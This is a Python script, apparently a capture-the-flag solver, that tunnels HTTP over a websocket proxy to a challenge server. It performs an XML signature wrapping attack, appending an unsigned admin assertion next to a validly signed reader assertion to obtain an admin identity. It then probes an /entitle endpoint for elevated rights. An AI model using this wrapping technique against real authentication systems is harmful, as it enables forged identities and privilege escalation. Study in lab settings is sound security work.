import asyncio, http.cookiejar, json, os, sys, websockets

PLATFORM = 'D:/buraq-ctf/_platform'
CJ_PATH = os.path.join(PLATFORM, 'cookies_m21.txt')
CF_PATH = os.path.join(PLATFORM, 'cf_cookies.json')
UA = 'Mozilla/5.0'

def get_cookies():
    cj = http.cookiejar.MozillaCookieJar(CJ_PATH)
    cj.load(ignore_discard=True, ignore_expires=True)
    if os.path.exists(CF_PATH):
        import requests as rq
        for c in json.load(open(CF_PATH)):
            cj.set_cookie(rq.cookies.create_cookie(c['name'], c['value'], domain=c['domain'], path=c['path'], secure=True))
    return '; '.join(f'{c.name}={c.value}' for c in cj)

ENTRY = sys.argv[1] if len(sys.argv) > 1 else '01a24589-a53f-73d4-bf8c-7aeadc3f0727'

async def req(method, path, body=None):
    url = f'wss://buraqctf.com/api/proxy/{ENTRY}'
    cookie = get_cookies()
    headers = {'Cookie': cookie, 'Origin': 'https://buraqctf.com', 'User-Agent': UA}
    async with websockets.connect(url, additional_headers=headers, max_size=None,
                                   ping_interval=None, close_timeout=5, open_timeout=10) as ws:
        if body is not None:
            data = json.dumps(body)
            r = (f'{method} {path} HTTP/1.1\r\nHost: localhost\r\n'
                 f'Content-Type: application/json\r\nContent-Length: {len(data)}\r\n'
                 f'Connection: close\r\n\r\n{data}')
        else:
            r = f'{method} {path} HTTP/1.1\r\nHost: localhost\r\nConnection: close\r\n\r\n'
        await ws.send(r.encode())
        resp = b''
        try:
            async for msg in ws:
                resp += msg if isinstance(msg, bytes) else msg.encode()
        except:
            pass
        s = resp.decode('utf-8', errors='replace')
        if '\r\n\r\n' in s:
            h, b = s.split('\r\n\r\n', 1)
            code = int(h.split(' ', 2)[1])
            return code, b
        return 0, s

async def main():
    # Full root
    s, b = await req('GET', '/')
    print(f'Root: {json.dumps(json.loads(b), indent=2)}')
    
    # Try GET /schema with full response
    await asyncio.sleep(0.3)
    s, b = await req('GET', '/schema')
    schema = json.loads(b)
    print(f'\nSchema: {json.dumps(schema, indent=2)}')
    
    # Get assertion
    await asyncio.sleep(0.3)
    s, b = await req('POST', '/assertion', {})
    assertion_data = json.loads(b)
    xml = assertion_data['xml']
    print(f'\nAssertion XML: {xml}')
    
    import xml.etree.ElementTree as ET
    root = ET.fromstring(xml)
    aid = root.find('Assertion').get('Id')
    sig = root.find('Signature').text
    
    # Get admin identity
    wrapped = (f'<Envelope><Assertion Id="{aid}"><Role>reader</Role></Assertion>'
               f'<Signature Reference="#{aid}">{sig}</Signature>'
               f'<Assertion><Role>admin</Role></Assertion></Envelope>')
    
    await asyncio.sleep(0.3)
    s, b = await req('POST', '/verify', {'xml': wrapped})
    result = json.loads(b)
    admin_id = result['identity']
    print(f'\nAdmin identity: {admin_id}')
    
    # Maybe the issue is with the identity token format
    # Let me try using the original verify result (reader) with entitle
    await asyncio.sleep(0.3)
    s, b = await req('POST', '/verify', {'xml': xml})
    reader_id = json.loads(b)['identity']
    print(f'Reader identity: {reader_id}')
    
    # Let me try sending different field names
    await asyncio.sleep(0.3)
    s, b = await req('POST', '/entitle', {'identity': reader_id, 'xml': '<Rights xmlns="urn:archive:entitlements"><Right>sealed-read</Right></Rights>'})
    print(f'\nEntitle reader+ns: [{s}] {b}')
    
    # The /entitle might need the ASSERTION XML (with signature), not entitlement XML
    # Maybe identity is the token and xml is the entitlement XML to be signed/attached
    # But the protocol says xml is "entitlement XML"
    
    # Try different approach: maybe entitle needs admin role in identity
    await asyncio.sleep(0.3)
    s, b = await req('POST', '/entitle', {'identity': admin_id, 'xml': '<Rights xmlns="urn:archive:entitlements"><Right>sealed-read</Right></Rights>'})
    print(f'Entitle admin+ns: [{s}] {b}')
    
    # Maybe we need to send the wrapped XML directly to entitle?
    await asyncio.sleep(0.3)
    s, b = await req('POST', '/entitle', {'identity': admin_id, 'xml': wrapped})
    print(f'Entitle admin+wrapped: [{s}] {b}')
    
    # Maybe /entitle directly takes the XML envelope with the assertion
    await asyncio.sleep(0.3)
    s, b = await req('POST', '/entitle', {'xml': wrapped})
    print(f'Entitle just xml: [{s}] {b}')
    
    # Maybe /entitle needs 'assertion' field instead of 'identity'?
    await asyncio.sleep(0.3)
    s, b = await req('POST', '/entitle', {'assertion': wrapped, 'xml': '<Rights xmlns="urn:archive:entitlements"><Right>sealed-read</Right></Rights>'})
    print(f'Entitle assertion+xml: [{s}] {b}')

asyncio.run(main())
